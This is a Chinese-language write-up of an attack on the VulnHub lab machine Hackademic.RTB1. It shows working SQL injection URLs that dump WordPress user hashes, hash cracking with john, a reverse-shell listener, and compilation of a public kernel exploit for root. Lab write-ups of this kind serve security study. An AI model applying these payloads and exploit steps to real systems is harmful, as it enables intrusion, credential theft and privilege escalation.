---
date: 2023-08-10T10:24:45+08:00
title : 'VulnHub-Hackademic.RTB1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Thu Aug 10 03:28:45 2023 as: nmap -sT -sC -sV -O -A -p22,80 -o reports/nmap-details 10.1.1.134
Nmap scan report for 10.1.1.134
Host is up (0.00059s latency).

PORT   STATE  SERVICE VERSION
22/tcp closed ssh
80/tcp open   http    Apache httpd 2.2.15 ((Fedora))
|_http-title: Hackademic.RTB1
|_http-server-header: Apache/2.2.15 (Fedora)
| http-methods:
|_  Potentially risky methods: TRACE
MAC Address: 00:0C:29:01:8A:4D (VMware)
Device type: general purpose|media device|storage-misc|webcam|WAP
Running (JUST GUESSING): Linux 2.6.X|3.X (97%), LG embedded (92%), HP embedded (92%), Tandberg embedded (91%), Infomir embedded (91%), Ubiquiti embedded (91%), Ubiquiti AirOS 5.X (91%)
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/h:hp:p2000_g3 cpe:/h:infomir:mag-250 cpe:/o:linux:linux_kernel:2.6.32 cpe:/h:ubnt:airmax_nanostation cpe:/o:linux:linux_kernel:3 cpe:/o:ubnt:airos:5.2.6
Aggressive OS guesses: Linux 2.6.22 - 2.6.36 (97%), Linux 2.6.23 - 2.6.38 (94%), Linux 2.6.31 - 2.6.35 (94%), Linux 2.6.9 - 2.6.27 (94%), LG Bp430 Blu-ray Player (92%), Linux 2.6.32 (92%), Linux 2.6.39 (92%), HP P2000 G3 NAS device (92%), Linux 2.6.22 (92%), Tandberg Video Conference System (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop

$ gobuster dir -u http://10.1.1.134 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/index.html           (Status: 200) [Size: 1475]
/.html                (Status: 403) [Size: 283]
/phpmyadmin           (Status: 403) [Size: 288]
```

在这个链接看到了错误回显http://10.1.1.134/Hackademic_RTB1/?cat=1'

```text
http://10.1.1.134/Hackademic_RTB1/?cat=1 order by 1
```

按第一列排序，第一列存在就不会报错

从第6列开始就不存在了

这样的联合查询没有任何回显

但是我们通过之前的测试可知我们可以通过一些错误来获得回显

我们可以发现原sql语句是限制了第一行

我们通过与之前的正常页面比较可以得出Uncategorized应该就是第一行

```text
http://10.1.1.134/Hackademic_RTB1/?cat=0 union select 1,2,3,4,5,6
```

因为它只显示第一行，那么我们修改cat_id 使原来的sql语句失去含义，这样输出的语句就应该是输出的我们的联合查询的信息

显示了2，那么应该是说第二列是有数据的

看到了运行的用户是数据库的root

这里对于wordpress的数据库结结构不熟悉的可以自行谷歌

可以看到是有回显的

```text
http://10.1.1.134/Hackademic_RTB1/?cat=0 union select  1,group_concat(id,0x2d,user_login,0x2d,user_pass,0x2d,user_level),3,4,5 from wp_users
```

这里我说的长一点

id是wp_users表中的用户id

user_login和user_pass就是用户的凭证，这里的password可以看到是加密的

user_level是用户权限，数值越高权限越大

0x2d是“-”分隔符，这样看起来舒服

我们通过这些数据基本可以锁定我们最感兴趣的level10的GeorgeMiller用户

```text
id - user_login - user_pass - user_level
1-NickJames-21232f297a57a5a743894a0e4a801fc3-1,
2-JohnSmith-b986448f0bb9e5e124ca91d3d650f52c-0,
3-GeorgeMiller-7cbb3252ba6b7e9c422fac5334d22054-10,
4-TonyBlack-a6e514f9486b83cb53d8d932f9a04292-0,
5-JasonKonnors-8601f6e1028a8e8a966f6c33fcd9aec4-0,
6-MaxBucky-50484c19f1afdaf3841a0d821ed393d2-0
```

这里就是破解hash，WordPress是md5加密

```text
$ john --format='Raw-MD5' --wordlist=/usr/share/wordlists/rockyou.txt hash
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-MD5 [MD5 128/128 AVX 4x3])
Warning: no OpenMP support for this hash type, consider --fork=4
Press 'q' or Ctrl-C to abort, almost any other key for status
q1w2e3           (?)
1g 0:00:00:00 DONE (2023-08-10 08:48) 50.00g/s 192000p/s 192000c/s 192000C/s 19871987..dodgers
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed.
```

访问http://10.1.1.134/Hackademic_RTB1/wp-admin

可能有重定向，但这个网站是是不变的

成功进入后台

在这里把php加入允许上传的文件类型和勾选"Allow File Upload"，保存设置

直接访问！！！地址都给了

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [10.1.1.129] from (UNKNOWN) [10.1.1.134] 34154
Linux HackademicRTB1 2.6.31.5-127.fc12.i686 #1 SMP Sat Nov 7 21:41:45 EST 2009 i686 i686 i386 GNU/Linux
 01:24:33 up  1:34,  0 users,  load average: 0.08, 0.02, 0.01
USER     TTY      FROM              LOGIN@   IDLE   JCPU   PCPU WHAT
uid=48(apache) gid=489(apache) groups=489(apache)
sh: no job control in this shell
sh-4.0$ id
id
uid=48(apache) gid=489(apache) groups=489(apache)
```

成功获得webshell

```text
$ searchsploit kernel 2.6.3 |grep Privilege
Linux Kernel 2.6.36-rc8 - 'RDS Protocol' Local Privilege Escalation                                           | linux/local/15285.c
```

尝试这个

```text
sh-4.0$ gcc 15285.c -o up
sh-4.0$ ./up
[*] Linux kernel >= 2.6.30 RDS socket exploit
[*] by Dan Rosenberg
[*] Resolving kernel addresses...
 [+] Resolved security_ops to 0xc0aa19ac
 [+] Resolved default_security_ops to 0xc0955c6c
 [+] Resolved cap_ptrace_traceme to 0xc055d9d7
 [+] Resolved commit_creds to 0xc044e5f1
 [+] Resolved prepare_kernel_cred to 0xc044e452
[*] Overwriting security ops...
[*] Linux kernel >= 2.6.30 RDS socket exploit
[*] by Dan Rosenberg
[*] Resolving kernel addresses...
 [+] Resolved security_ops to 0xc0aa19ac
 [+] Resolved default_security_ops to 0xc0955c6c
 [+] Resolved cap_ptrace_traceme to 0xc055d9d7
 [+] Resolved commit_creds to 0xc044e5f1
 [+] Resolved prepare_kernel_cred to 0xc044e452
[*] Overwriting security ops...
[*] Overwriting function pointer...
[*] Linux kernel >= 2.6.30 RDS socket exploit
[*] by Dan Rosenberg
[*] Resolving kernel addresses...
 [+] Resolved security_ops to 0xc0aa19ac
 [+] Resolved default_security_ops to 0xc0955c6c
 [+] Resolved cap_ptrace_traceme to 0xc055d9d7
 [+] Resolved commit_creds to 0xc044e5f1
 [+] Resolved prepare_kernel_cred to 0xc044e452
[*] Overwriting security ops...
[*] Overwriting function pointer...
[*] Triggering payload...
[*] Restoring function pointer...
whoami
root
id
uid=0(root) gid=0(root)

python -c 'import pty;pty.spawn("/bin/bash")'
[root@HackademicRTB1 tmp]# export TERM=xterm-color
export TERM=xterm-color
[root@HackademicRTB1 tmp]#
```

升一下交互性

```text
[root@HackademicRTB1 root]# cat key.txt
Yeah!!
You must be proud because you 've got the password to complete the First *Realistic* Hackademic Challenge (Hackademic.RTB1) :)

$_d&jgQ>>ak\#b"(Hx"o<la_%

Regards,
mr.pr0n || p0wnbox.Team || 2011
http://p0wnbox.com
```
